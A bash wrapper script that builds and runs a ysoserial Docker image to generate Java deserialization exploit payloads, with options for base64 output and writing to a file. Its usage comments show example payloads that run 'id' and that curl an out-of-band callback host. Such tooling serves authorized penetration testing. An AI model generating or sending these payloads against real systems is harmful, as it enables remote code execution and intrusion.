#!/usr/bin/env bash
#
# start.sh — convenience wrapper around the ysoserial Docker image.
#
# Usage:
#   ./start.sh                         # list available payload generators
#   ./start.sh <payload> '<command>'   # generate a payload (raw bytes to stdout)
#
# Options:
#   -b, --base64     base64-encode the payload (single line, no wrapping)
#   -o, --out FILE   write the payload to FILE (relative paths land in ./out)
#   -h, --help       show this help
#
# Examples:
#   ./start.sh CommonsCollections4 'id'
#   ./start.sh -b CommonsCollections4 'id'
#   ./start.sh -o cc4.bin CommonsCollections4 'curl http://x.oastify.com'
#   ./start.sh URLDNS http://YOUR-ID.oastify.com
#
set -euo pipefail

cd "$(dirname "$0")"

BASE64=0
OUT=""

usage() { sed -n '3,18p' "$0" | sed 's/^# \{0,1\}//'; }

# Parse our own flags (must come before the payload name).
while [ $# -gt 0 ]; do
  case "$1" in
    -b|--base64) BASE64=1; shift ;;
    -o|--out)    OUT="${2:?-o needs a filename}"; shift 2 ;;
    -h|--help)   usage; exit 0 ;;
    --)          shift; break ;;
    -*)          echo "Unknown option: $1" >&2; usage; exit 1 ;;
    *)           break ;;
  esac
done

# Build the image on first run (quiet if already built).
if ! docker image inspect ysoserial:local >/dev/null 2>&1; then
  echo "[*] Building ysoserial image (first run)..." >&2
  docker compose build
fi

# No payload given: just print the generator list.
if [ $# -eq 0 ]; then
  docker compose run --rm ysoserial
  exit 0
fi

# Generate. Capture raw bytes, then optionally transform/save.
tmp="$(mktemp)"
trap 'rm -f "$tmp"' EXIT
docker compose run --rm -T ysoserial "$@" > "$tmp"

emit() {
  if [ "$BASE64" -eq 1 ]; then
    base64 < "$tmp" | tr -d '\n'; echo
  else
    cat "$tmp"
  fi
}

if [ -n "$OUT" ]; then
  # Relative paths go into ./out so they also appear in the mounted volume.
  case "$OUT" in /*) dest="$OUT" ;; *) mkdir -p out; dest="out/$OUT" ;; esac
  emit > "$dest"
  echo "[+] Wrote payload to $dest" >&2
else
  emit
fi
